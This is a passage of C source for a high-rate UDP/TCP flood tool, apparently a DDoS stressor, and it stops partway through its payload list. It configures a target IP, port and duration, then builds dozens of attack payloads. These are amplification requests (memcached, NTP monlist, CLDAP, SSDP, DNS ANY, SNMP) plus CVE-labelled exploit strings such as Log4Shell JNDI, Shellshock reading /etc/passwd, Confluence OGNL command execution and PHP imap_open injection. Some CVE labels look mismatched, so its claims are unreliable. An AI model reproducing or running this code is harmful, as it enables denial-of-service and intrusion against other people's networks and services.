#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <pthread.h>
#include <sched.h>
#include <time.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <netinet/udp.h>
#include <netinet/tcp.h>
#include <netinet/in.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <errno.h>
#include <fcntl.h>
#include <sys/uio.h>
#include <signal.h>
#include <sys/epoll.h>
#include <sys/resource.h>
#include <sys/mman.h>

/* ==================== TUNABLE CONSTANTS ==================== */
#define MAX_PACKET_SIZE     1472
#define MAX_THREADS         1024
#define MAX_BURST           4096                   /* massive burst */
#define MAX_PAYLOADS        10000
#define SOCKETS_PER_THREAD  256                    /* 256 sockets/thread */
#define TIME_CHECK_INTERVAL 16384
#define SNDBUF_SIZE         (512 * 1024 * 1024)    /* 512MB */
#define GSO_SEGMENT_SIZE    1472
#define GSO_BATCH_SIZE      65507
#define UDP_SEGMENT          103
#define GSO_SENDS_PER_LOOP  16
#define SENDMMSG_SOCKS      16                     /* 16 sockets per sendmmsg round */
#define MUTATE_INTERVAL     16
#define PREFETCH_DEPTH      16                     /* prefetch 16 payloads deep */
#define MSG_MORE_BATCH      8                      /* MSG_MORE batching count */

/* Attack modes */
#define MODE_UDP   0
#define MODE_TCP   1
#define MODE_BOTH  2

typedef struct {
    char ip_target[64];
    int port;
    int duration;
    int packet_size;
    int threads;
    int burst_size;
    int num_processes;
    int use_gso;
    int attack_mode;
} config_t;

typedef struct {
    config_t *cfg;
    int thread_id;
    int process_id;
    int use_tcp;
} thread_arg_t;

/* ==================== PAYLOAD STORAGE ==================== */
static char payloads[MAX_PAYLOADS][MAX_PACKET_SIZE] __attribute__((aligned(64)));
static int payload_lens[MAX_PAYLOADS] __attribute__((aligned(64)));
static int total_payloads = 0;

/* ==================== PRNG + LFSR ==================== */
static __thread uint32_t lfsr_idx = 1;
static __thread uint32_t lfsr_mask = 0;
static __thread uint64_t s0, s1;

static inline void seed_rng(int id) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    s0 = (uint64_t)ts.tv_nsec ^ ((uint64_t)id << 32) ^ (uint64_t)getpid() ^ 0xBEEFCAFE12345678ULL;
    s1 = s0 * 6364136223846793005ULL + 1442695040888963407ULL;
    if (s0 == 0) s0 = 0xdeadbeefcafe1234ULL;
    if (s1 == 0) s1 = 0x1234567890abcdefULL;
}

static inline uint64_t fast_rand(void) {
    uint64_t x = s0;
    uint64_t y = s1;
    s0 = y;
    x ^= x << 23;
    s1 = x ^ y ^ (x >> 17) ^ (y >> 26);
    return s1 + y;
}

static inline void init_lfsr(void) {
    uint32_t n = 1;
    while (n < (uint32_t)total_payloads) n <<= 1;
    lfsr_mask = n - 1;
    lfsr_idx = 1;
}

static inline int next_payload_idx(void) {
    lfsr_idx >>= 1;
    if (lfsr_idx == 0) {
        lfsr_idx = lfsr_mask >> 1;
        lfsr_idx ^= 0xB400u;
    }
    int idx = lfsr_idx & lfsr_mask;
    if (idx >= total_payloads) idx = idx % total_payloads;
    return idx;
}

static inline void mutate_payload(char *buf, int len, uint64_t key) {
    int i = 0;
    for (; i + 8 <= len; i += 8)
        *(uint64_t *)(buf + i) ^= key;
    for (; i < len; i++)
        buf[i] ^= (uint8_t)(key >> (8 * (i & 7)));
}

/* ==================== PAYLOAD GENERATION ==================== */
static void add_payload(const unsigned char *data, int len) {
    if (total_payloads >= MAX_PAYLOADS || len > MAX_PACKET_SIZE || len <= 0) return;
    memcpy(payloads[total_payloads], data, len);
    payload_lens[total_payloads] = len;
    total_payloads++;
}

static void generate_payloads(void) {

    /* ============================================================
     *  SECTION 1: AMPLIFICATION VECTORS (high bandwidth multiply)
     * ============================================================ */

    /* Memcached stats — amplification ~51000x (CVE-2018-1000115) */
    const unsigned char memcached_stats[] = "\x00\x00\x00\x00\x00\x01\x00\x00stats\r\n";
    add_payload(memcached_stats, sizeof(memcached_stats) - 1);

    const unsigned char memcached_get[] = "\x00\x00\x00\x00\x00\x01\x00\x00gets key\r\n";
    add_payload(memcached_get, sizeof(memcached_get) - 1);

    /* NTP monlist — amplification ~557x (CVE-2013-5211) */
    const unsigned char ntp_v2_monlist[] = "\x17\x00\x03\x2a\x00\x00\x00\x00";
    add_payload(ntp_v2_monlist, sizeof(ntp_v2_monlist));

    const unsigned char ntp_v2_monlist2[] = "\x17\x00\x03\x2a\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(ntp_v2_monlist2, sizeof(ntp_v2_monlist2) - 1);

    /* NTP mode 7 private (reqnonce) — amplification ~100x */
    const unsigned char ntp_mode7[] = "\x1b\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x03\x00\x00";
    add_payload(ntp_mode7, sizeof(ntp_mode7) - 1);

    /* CLDAP — amplification ~56x (CVE-2017-15708 related) */
    const unsigned char cldap1[] = "\x30\x84\x00\x00\x00\x29\x02\x01\x01\x63\x84\x00\x00\x00\x22\x04\x00\x0a\x01\x00\x0a\x01\x00\x02\x01\x00\x02\x01\x00\x01\x01\x00\xa0\x84\x00\x00\x00\x0c\x30\x84\x00\x00\x00\x08\x04\x00\x04\x00\x04\x00\x04\x00";
    add_payload(cldap1, sizeof(cldap1) - 1);

    /* CLDAP variant with different search scope */
    const unsigned char cldap2[] = "\x30\x25\x02\x01\x01\x63\x20\x04\x00\x0a\x01\x00\x0a\x01\x00\x02\x01\x00\x02\x01\x00\x01\x01\x00\xa0\x07\xa0\x05\x04\x00\x30\x03\x04\x01\x2a";
    add_payload(cldap2, sizeof(cldap2) - 1);

    /* SSDP M-SEARCH — amplification ~30x */
    const unsigned char ssdp1[] = "M-SEARCH * HTTP/1.1\r\nHOST:239.255.255.250:1900\r\nMAN:\"ssdp:discover\"\r\nST:ssdp:all\r\nMX:2\r\n\r\n";
    add_payload(ssdp1, sizeof(ssdp1) - 1);

    const unsigned char ssdp2[] = "M-SEARCH * HTTP/1.1\r\nHOST:239.255.255.250:1900\r\nMAN:\"ssdp:discover\"\r\nST:upnp:rootdevice\r\nMX:3\r\n\r\n";
    add_payload(ssdp2, sizeof(ssdp2) - 1);

    const unsigned char ssdp3[] = "M-SEARCH * HTTP/1.1\r\nHOST:239.255.255.250:1900\r\nMAN:\"ssdp:discover\"\r\nST:urn:schemas-upnp-org:device:InternetGatewayDevice:1\r\nMX:3\r\n\r\n";
    add_payload(ssdp3, sizeof(ssdp3) - 1);

    /* DNS amplification — ~28-54x */

    /* CVE-2015-5477 BIND TKEY DoS — crafted TKEY query triggers assertion */
    const unsigned char dns_tkey[] = "\x00\x01\x01\x00\x00\x01\x00\x00\x00\x00\x00\x01"
        "\x03www\x06google\x03com\x00\x00\x24\x00\x01"
        "\x00\x00\x29\x10\x00\x00\x00\x00\x00\x00\x00";
    add_payload(dns_tkey, sizeof(dns_tkey) - 1);

    /* CVE-2016-2776 BIND lwresd DoS — crafted lwres query */
    const unsigned char dns_lwres[] = "\x00\x02\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
        "\x03www\x06google\x03com\x00\x00\x01\x00\x01";
    add_payload(dns_lwres, sizeof(dns_lwres) - 1);

    /* CVE-2020-8616 BIND TCP DoS — crafted TSIG */
    const unsigned char dns_tsig[] = "\x00\x03\x01\x00\x00\x01\x00\x00\x00\x00\x00\x01"
        "\x03www\x06google\x03com\x00\x00\x01\x00\x01"
        "\x00\x00\x29\x10\x00\x00\x00\x00\x00\x00\x00";
    add_payload(dns_tsig, sizeof(dns_tsig) - 1);

    /* CVE-2020-8617 BIND UPDATE DoS */
    const unsigned char dns_update[] = "\x00\x04\x28\x00\x00\x01\x00\x00\x00\x01\x00\x01"
        "\x03www\x06google\x03com\x00\x00\x06\x00\x01"
        "\x03www\x06google\x03com\x00\x00\x06\x00\x01\x00\x00\x00\x3c\x00\x1c"
        "\x01ns\x06google\x03com\x00\x00\x00\x00\x00\x00";
    add_payload(dns_update, sizeof(dns_update) - 1);

    /* CVE-2017-3135 BIND NXDOMAIN caching DoS */
    const unsigned char dns_nxdomain[] = "\x00\x05\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
        "\x06nonexist\x06domain\x03com\x00\x00\x01\x00\x01";
    add_payload(dns_nxdomain, sizeof(dns_nxdomain) - 1);

    /* CVE-2018-5744 BIND dyndb LDAP DoS */
    const unsigned char dns_dyndb[] = "\x00\x06\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
        "\x04test\x06dyndb\x03com\x00\x00\x01\x00\x01";
    add_payload(dns_dyndb, sizeof(dns_dyndb) - 1);

    /* CVE-2023-50387 KeyTrap DNSSEC — triggers CPU exhaustion */
    const unsigned char dns_keytrap[] = "\x00\x07\x01\x20\x00\x01\x00\x00\x00\x00\x00\x01"
        "\x03www\x06google\x03com\x00\x00\x2e\x00\x01"
        "\x00\x00\x29\x10\x00\x00\x00\x80\x00\x00\x00";
    add_payload(dns_keytrap, sizeof(dns_keytrap) - 1);

    /* DNS ANY query — amplification ~28x */
    const unsigned char dns_any[] = "\xaa\xaa\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03www\x06govdot\x03com\x00\x00\xFF\x00\x01";
    add_payload(dns_any, sizeof(dns_any) - 1);

    /* DNS TXT record query — can trigger large responses */
    const unsigned char dns_txt[] = "\xbb\xbb\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03www\x06google\x03com\x00\x00\x10\x00\x01";
    add_payload(dns_txt, sizeof(dns_txt) - 1);

    /* DNS AAAA query */
    const unsigned char dns_aaaa[] = "\xcc\xcc\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x03www\x06google\x03com\x00\x00\x1c\x00\x01";
    add_payload(dns_aaaa, sizeof(dns_aaaa) - 1);

    /* DNS MX query */
    const unsigned char dns_mx[] = "\xdd\xdd\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x06google\x03com\x00\x00\x0f\x00\x01";
    add_payload(dns_mx, sizeof(dns_mx) - 1);

    /* DNS SRV query */
    const unsigned char dns_srv[] = "\xee\xee\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x04_tcp\x04smtp\x06google\x03com\x00\x00\x21\x00\x01";
    add_payload(dns_srv, sizeof(dns_srv) - 1);

    /* DNS SOA query */
    const unsigned char dns_soa[] = "\xff\xff\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x06google\x03com\x00\x00\x06\x00\x01";
    add_payload(dns_soa, sizeof(dns_soa) - 1);

    /* SNMP v2c public — amplification ~6x */
    const unsigned char snmp1[] = "\x30\x26\x02\x01\x01\x04\x06public\xa0\x19\x02\x04\x71\xb6\xe1\x0d\x02\x01\x00\x02\x01\x00\x30\x0b\x30\x09\x06\x05\x2b\x06\x01\x02\x01\x05\x00";
    add_payload(snmp1, sizeof(snmp1) - 1);

    /* SNMP v1 public */
    const unsigned char snmp2[] = "\x30\x29\x02\x01\x00\x04\x06public\xa0\x1c\x02\x04\x00\x00\x00\x01\x02\x01\x00\x02\x01\x00\x30\x0e\x30\x0c\x06\x08\x2b\x06\x01\x02\x01\x01\x03\x00\x05\x00";
    add_payload(snmp2, sizeof(snmp2) - 1);

    /* SNMP v3 engine discovery */
    const unsigned char snmp3_disc[] = "\x30\x30\x02\x01\x03\x30\x0f\x02\x04\x00\x00\x00\x01\x02\x03\x00\xff\xff\x04\x01\x03\x02\x01\x03\x30\x12\x04\x00\x02\x01\x00\x02\x01\x00\x30\x05\x30\x03\x04\x01\x00";
    add_payload(snmp3_disc, sizeof(snmp3_disc) - 1);

    /* CharGEN — amplification ~350x (CVE-2010-0291 related) */
    const unsigned char chargen[] = "\x00";
    add_payload(chargen, sizeof(chargen));

    /* RIPv1 request — amplification ~13x */
    const unsigned char rip1[] = "\x01\x02\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x10";
    add_payload(rip1, sizeof(rip1) - 1);

    /* RIPv2 request */
    const unsigned char rip2[] = "\x01\x02\x00\x00\x00\x02\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00\x00\x00\x00\x00\x00\x10\x00\x00\x00\x00\x00";
    add_payload(rip2, sizeof(rip2) - 1);

    /* QOTD — amplification ~100x */
    const unsigned char qotd[] = "\x00";
    add_payload(qotd, sizeof(qotd));

    /* Portmapper DUMP — amplification ~7x */
    const unsigned char portmap_dump[] = "\x00\x00\x00\x00\x00\x00\x00\x02\x00\x01\x86\xa0\x00\x00\x00\x02\x00\x00\x00\x04\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(portmap_dump, sizeof(portmap_dump) - 1);

    /* Portmapper GETPORT for mountd */
    const unsigned char portmap_mount[] = "\x00\x00\x00\x00\x00\x00\x00\x02\x00\x01\x86\xa0\x00\x00\x00\x03\x00\x00\x00\x01\x00\x00\x00\x10\x00\x00\x00\x00";
    add_payload(portmap_mount, sizeof(portmap_mount) - 1);

    /* Portmapper GETPORT for NFS */
    const unsigned char portmap_nfs[] = "\x00\x00\x00\x00\x00\x00\x00\x02\x00\x01\x86\xa0\x00\x00\x00\x03\x00\x00\x00\x01\x00\x01\x86\xa3\x00\x00\x00\x00\x00\x00\x00\x02\x00\x00\x00\x00";
    add_payload(portmap_nfs, sizeof(portmap_nfs) - 1);

    /* mDNS — amplification ~5x */
    const unsigned char mdns1[] = "\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x09_services\x07_dns-sd\x04_udp\x05local\x00\x00\x0C\x00\x01";
    add_payload(mdns1, sizeof(mdns1) - 1);

    /* mDNS ANY */
    const unsigned char mdns2[] = "\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x05_http\x04_tcp\x05local\x00\x00\xFF\x00\x01";
    add_payload(mdns2, sizeof(mdns2) - 1);

    /* WS-Discovery — amplification ~150x (CVE-2017-15708 related) */
    const unsigned char wsd1[] =
        "<?xml version=\"1.0\" encoding=\"utf-8\" ?>"
        "<soap:Envelope xmlns:soap=\"http://www.w3.org/2003/05/soap-envelope\" "
        "xmlns:wsa=\"http://schemas.xmlsoap.org/ws/2004/08/addressing\" "
        "xmlns:wsd=\"http://schemas.xmlsoap.org/ws/2005/04/discovery\">"
        "<soap:Header>"
        "<wsa:Action>http://schemas.xmlsoap.org/ws/2005/04/discovery/Probe</wsa:Action>"
        "<wsa:MessageID>urn:uuid:12345678-abcd-efff-1234-abcdefabcdef</wsa:MessageID>"
        "<wsa:To>urn:schemas-xmlsoap-org:ws:2005:04:discovery</wsa:To>"
        "</soap:Header>"
        "<soap:Body><wsd:Probe/></soap:Body>"
        "</soap:Envelope>";
    add_payload((unsigned char *)wsd1, strlen((char *)wsd1));

    /* WS-Discovery Resolve */
    const unsigned char wsd2[] =
        "<?xml version=\"1.0\" encoding=\"utf-8\" ?>"
        "<soap:Envelope xmlns:soap=\"http://www.w3.org/2003/05/soap-envelope\">"
        "<soap:Header><wsa:Action>http://schemas.xmlsoap.org/ws/2005/04/discovery/Resolve</wsa:Action>"
        "<wsa:MessageID>urn:uuid:aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee</wsa:MessageID>"
        "</soap:Header><soap:Body><wsd:Resolve/></soap:Body></soap:Envelope>";
    add_payload((unsigned char *)wsd2, strlen((char *)wsd2));

    /* ============================================================
     *  SECTION 2: CVE-SPECIFIC EXPLOIT PAYLOADS
     * ============================================================ */

    /* CVE-2024-3400 PAN-OS GlobalProtect RCE — crafted UDP config session */
    const unsigned char panos_session[] = "\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(panos_session, sizeof(panos_session) - 1);

    /* CVE-2023-46805 Ivanti Connect Secure — VPN UDP probe */
    const unsigned char ivanti_probe[] = "\x00\x11\x22\x33\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(ivanti_probe, sizeof(ivanti_probe) - 1);

    /* CVE-2022-26134 Atlassian Confluence OGNL — UDP probe variant */
    const unsigned char confluence_probe[] = "GET /%24%7B%28%23a%3D%40org.apache.commons.io.IOUtils%40toString%28%40java.lang.Runtime%40getRuntime%28%29.exec%28%22id%22%29.getInputStream%28%29%2C%22utf-8%22%29%29%7D/ HTTP/1.0\r\n\r\n";
    add_payload((unsigned char *)confluence_probe, strlen((char *)confluence_probe));

    /* CVE-2021-44228 Log4Shell — JNDI LDAP lookup (UDP variant for log injection) */
    const unsigned char log4shell[] = "${jndi:ldap://127.0.0.1/a}";
    add_payload((unsigned char *)log4shell, strlen((char *)log4shell));

    /* CVE-2018-19518 PHP imap_open — crafted mailbox string */
    const unsigned char imap_rce[] = "/etc/passwd} -oProxyCommand=echo\\tSVR4|base64\\t-d|sh}";
    add_payload((unsigned char *)imap_rce, strlen((char *)imap_rce));

    /* CVE-2014-6271 ShellShock — bash env injection */
    const unsigned char shellshock[] = "() { :;}; /bin/bash -c 'cat /etc/passwd'";
    add_payload((unsigned char *)shellshock, strlen((char *)shellshock));

    /* CVE-2017-0144 EternalBlue — SMB probe over UDP (port 445/137/138) */
    const unsigned char eternalblue_probe[] = "\x00\x00\x00\x45\xff\x53\x4d\x42\x72\x00\x00\x00\x00\x18\x53\xc0\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xff\xfe\x00\x00\x00\x00\x00\x62\x00\x02\x50\x43\x20\x4e\x45\x54\x57\x4f\x52\x4b\x20\x50\x52\x4f\x47\x52\x41\x4d\x20\x31\x2e\x30\x00\x02\x4c\x41\x4e\x4d\x41\x4e\x31\x2e\x30\x00\x02\x57\x69\x6e\x64\x6f\x77\x73\x20\x66\x6f\x72\x20\x57\x6f\x72\x6b\x67\x72\x6f\x75\x70\x73\x20\x33\x2e\x31\x61\x00\x02\x4c\x4d\x31\x2e\x32\x58\x30\x30\x32\x00\x02\x4c\x41\x4e\x4d\x41\x4e\x32\x2e\x31\x00\x02\x4e\x54\x20\x4c\x4d\x20\x30\x2e\x31\x32\x00";
    add_payload(eternalblue_probe, sizeof(eternalblue_probe) - 1);

    /* CVE-2020-1350 SIGRed — DNS crafted TCP-format over UDP */
    const unsigned char sigred[] = "\x00\x08\x01\x00\x00\x01\x00\x00\x00\x00\x00\x01"
        "\x03www\x06google\x03com\x00\x00\x06\x00\x01"
        "\x00\x00\x29\x10\x00\x00\x00\x80\x00\x00\x00";
    add_payload(sigred, sizeof(sigred) - 1);

    /* CVE-2023-44487 HTTP/2 Rapid Reset — probe via UDP */
    const unsigned char http2_reset[] = "\x00\x00\x00\x04\x00\x00\x00\x00\x00\x00\x00\x03\x00\x00\x00\x00\x00";
    add_payload(http2_reset, sizeof(http2_reset) - 1);

    /* CVE-2023-23397 Outlook NTLM — UDP notification probe */
    const unsigned char outlook_ntlm[] = "\x00\x00\x00\x00\x4e\x54\x4c\x4d\x53\x53\x50\x00\x01\x00\x00\x00";
    add_payload(outlook_ntlm, sizeof(outlook_ntlm) - 1);

    /* ============================================================
     *  SECTION 3: NETWORK PROTOCOL EXPLOITS
     * ============================================================ */

    /* OpenVPN P_CONTROL_HARD_RESET_CLIENT_V2 */
    const unsigned char ovpn1[] = "\x38\x01\x00\x00\x00\x00\x00\x00\x00";
    add_payload(ovpn1, sizeof(ovpn1) - 1);

    /* OpenVPN P_CONTROL_HARD_RESET_CLIENT_V3 */
    const unsigned char ovpn2[] = "\x38\x02\x00\x00\x00\x00\x00\x00\x00";
    add_payload(ovpn2, sizeof(ovpn2) - 1);

    /* OpenVPN P_KEY_METHOD_2 */
    const unsigned char ovpn3[] = "\x30\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00\x00\x00\x00\x00\x00";
    add_payload(ovpn3, sizeof(ovpn3) - 1);

    /* Wireguard Initiation Type 1 */
    unsigned char wg_init[148];
    memset(wg_init, 0, sizeof(wg_init));
    wg_init[0] = 0x01;
    add_payload(wg_init, sizeof(wg_init));

    /* Wireguard Response Type 2 */
    unsigned char wg_resp[92];
    memset(wg_resp, 0, sizeof(wg_resp));
    wg_resp[0] = 0x02;
    add_payload(wg_resp, sizeof(wg_resp));

    /* Wireguard Cookie Type 3 */
    unsigned char wg_cookie[64];
    memset(wg_cookie, 0, sizeof(wg_cookie));
    wg_cookie[0] = 0x03;
    add_payload(wg_cookie, sizeof(wg_cookie));

    /* Wireguard Data Type 4 */
    unsigned char wg_data[32];
    memset(wg_data, 0, sizeof(wg_data));
    wg_data[0] = 0x04;
    add_payload(wg_data, sizeof(wg_data));

    /* QUIC Initial — forces server to process 1200+ bytes */
    unsigned char quic_init[1200];
    memset(quic_init, 0, sizeof(quic_init));
    quic_init[0] = 0xc0;
    quic_init[1] = 0x00; quic_init[2] = 0x00; quic_init[3] = 0x00; quic_init[4] = 0x01;
    quic_init[5] = 0x08;
    add_payload(quic_init, 1200);

    /* QUIC 0-RTT Handshake */
    unsigned char quic_0rtt[1200];
    memset(quic_0rtt, 0, sizeof(quic_0rtt));
    quic_0rtt[0] = 0xd0;
    quic_0rtt[1] = 0x00; quic_0rtt[2] = 0x00; quic_0rtt[3] = 0x00; quic_0rtt[4] = 0x01;
    quic_0rtt[5] = 0x08;
    add_payload(quic_0rtt, 1200);

    /* QUIC Version Negotiation */
    const unsigned char quic_vn[] = "\x80\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x08\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(quic_vn, sizeof(quic_vn) - 1);

    /* IKEv2 SA_INIT — IKE Security Association */
    const unsigned char ike_sa[] = "\x00\x00\x00\x00\x00\x00\x00\x00\x21\x20\x22\x08\x00\x00\x00\x00\x00\x00\x00\x10\x00\x00\x00\x01\x03\x00\x00\x0c\x01\x00\x00\x0c\x80\x0e\x00\x80\x03\x00\x00\x08\x03\x00\x00\x02\x03\x00\x00\x08\x02\x00\x00\x02\x00\x00\x00\x08\x04\x00\x00\x02";
    add_payload(ike_sa, sizeof(ike_sa) - 1);

    /* IKEv2 IKE_SA_INIT with large SPI */
    const unsigned char ike_sa2[] = "\x01\x02\x03\x04\x05\x06\x07\x08\x00\x00\x00\x00\x00\x00\x00\x00\x21\x20\x22\x08\x00\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x01\x03\x00\x00\x0c\x01\x00\x00\x0c\x80\x0e\x00\x80";
    add_payload(ike_sa2, sizeof(ike_sa2) - 1);

    /* DTLS ClientHello — forces DTLS handshake */
    const unsigned char dtls_ch[] = "\x16\xfe\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x2e\x01\x00\x00\x22\x00\x00\x00\x00\x00\x00\x00\x22\xfe\xfd\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(dtls_ch, sizeof(dtls_ch) - 1);

    /* DTLS HelloVerifyRequest */
    const unsigned char dtls_hvr[] = "\x16\xfe\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x0f\x03\x00\x00\x03\x00\x00\x00\x00\x00\x00\x00\x03";
    add_payload(dtls_hvr, sizeof(dtls_hvr) - 1);

    /* RADIUS Access-Request (amplification ~5x) */
    const unsigned char radius[] = "\x01\x01\x00\x27\x01\x02\x03\x04\x05\x06\x07\x08\x09\x10\x11\x12\x13\x14\x15\x16"
        "\x01\x05\x61\x64\x6d\x69\x6e\x02\x12\x70\x61\x73\x73\x77\x6f\x72\x64";
    add_payload(radius, sizeof(radius) - 1);

    /* RADIUS Accounting-Request */
    const unsigned char radius_acct[] = "\x04\x01\x00\x27\x01\x02\x03\x04\x05\x06\x07\x08\x09\x10\x11\x12\x13\x14\x15\x16"
        "\x01\x05\x61\x64\x6d\x69\x6e\x02\x12\x70\x61\x73\x73\x77\x6f\x72\x64";
    add_payload(radius_acct, sizeof(radius_acct) - 1);

    /* NetBIOS Name Service — amplification ~4x */
    const unsigned char nbns[] = "\x80\x94\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x20\x43\x4b\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x41\x00\x00\x21\x00\x01";
    add_payload(nbns, sizeof(nbns) - 1);

    /* NetBIOS Datagram Service */
    const unsigned char nbds[] = "\x11\x02\x00\x00\x00\x00\x00\x20\x00\x01\x02\x03\x04\x05\x06\x07\x08\x09\x0a\x0b\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(nbds, sizeof(nbds) - 1);

    /* Citrix — amplification ~36x */
    const unsigned char citrix[] = "\x1e\x00\x01\x30\x02\xfd\xa8\xe3\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(citrix, sizeof(citrix) - 1);

    /* Citrix ICA Browser */
    const unsigned char citrix_ica[] = "\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(citrix_ica, sizeof(citrix_ica) - 1);

    /* Teamspeak 3 serverinfo */
    const unsigned char ts3[] = "\x05\xca\x7f\x16\x9c\x11\xf9\x89\x00\x00\x00\x00\x02";
    add_payload(ts3, sizeof(ts3) - 1);

    /* Teamspeak 3 serverquery */
    const unsigned char ts3_query[] = "\x54\x53\x33\x49\x4e\x49\x54\x31\x00\x65\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(ts3_query, sizeof(ts3_query) - 1);

    /* ARD Apple Remote Desktop — amplification ~35x */
    const unsigned char ard[] = "\x00\x14\x00\x01\x03";
    add_payload(ard, sizeof(ard) - 1);

    /* Sentinel License Manager — amplification ~6x */
    const unsigned char sentinel[] = "\x7a\x00\x00\x00\x00\x00";
    add_payload(sentinel, sizeof(sentinel) - 1);

    /* CoAP Discovery — amplification ~30x */
    const unsigned char coap1[] = "\x40\x01\x00\x01\xbb\x2e\x77\x65\x6c\x6c\x2d\x6b\x6e\x6f\x77\x6e\x04\x63\x6f\x72\x65";
    add_payload(coap1, sizeof(coap1) - 1);

    /* CoAP GET */
    const unsigned char coap2[] = "\x40\x01\x00\x02\xbb\x2e\x77\x65\x6c\x6c\x2d\x6b\x6e\x6f\x77\x6e\x04\x63\x6f\x72\x65";
    add_payload(coap2, sizeof(coap2) - 1);

    /* STUN Binding Request */
    const unsigned char stun1[] = "\x00\x01\x00\x00\x21\x12\xa4\x42\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(stun1, sizeof(stun1));

    /* STUN Shared Secret Request */
    const unsigned char stun2[] = "\x00\x02\x00\x00\x21\x12\xa4\x42\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(stun2, sizeof(stun2));

    /* RDP over UDP — MS-RDPEUDP */
    const unsigned char rdp_udp[] = "\x00\x00\x00\x00\x00\x00\x00\xff\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(rdp_udp, sizeof(rdp_udp) - 1);

    /* RDP UDP Connection Request */
    const unsigned char rdp_conn[] = "\x00\x00\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(rdp_conn, sizeof(rdp_conn) - 1);

    /* BGP OPEN — triggers BGP session */
    const unsigned char bgp_open[] = "\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\xff\x00\x13\x01\x04\xfe\x09\x00\xb4\x0a\x00\x00\x01\x00";
    add_payload(bgp_open, sizeof(bgp_open) - 1);

    /* HSRP Hello — Cisco Hot Standby */
    const unsigned char hsrp[] = "\x00\x00\x0c\x07\xac\x0a\x00\x00\x0c\x07\xac\x0a\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(hsrp, sizeof(hsrp) - 1);

    /* VRRP Advertisement */
    const unsigned char vrrp[] = "\x45\xc0\x00\x28\x00\x00\x00\x00\x40\x70\x00\x00\x01\x01\x01\x01\xe0\x00\x00\x12\x21\x00\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(vrrp, sizeof(vrrp) - 1);

    /* OSPF Hello */
    const unsigned char ospf[] = "\x02\x01\x00\x2c\x01\x01\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\xff\xff\xff\x00\x00\x0a\x12\x01\x00\x00\x00\x28\x0a\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(ospf, sizeof(ospf) - 1);

    /* L2TP SCCRQ — L2TPv2 tunnel initiation */
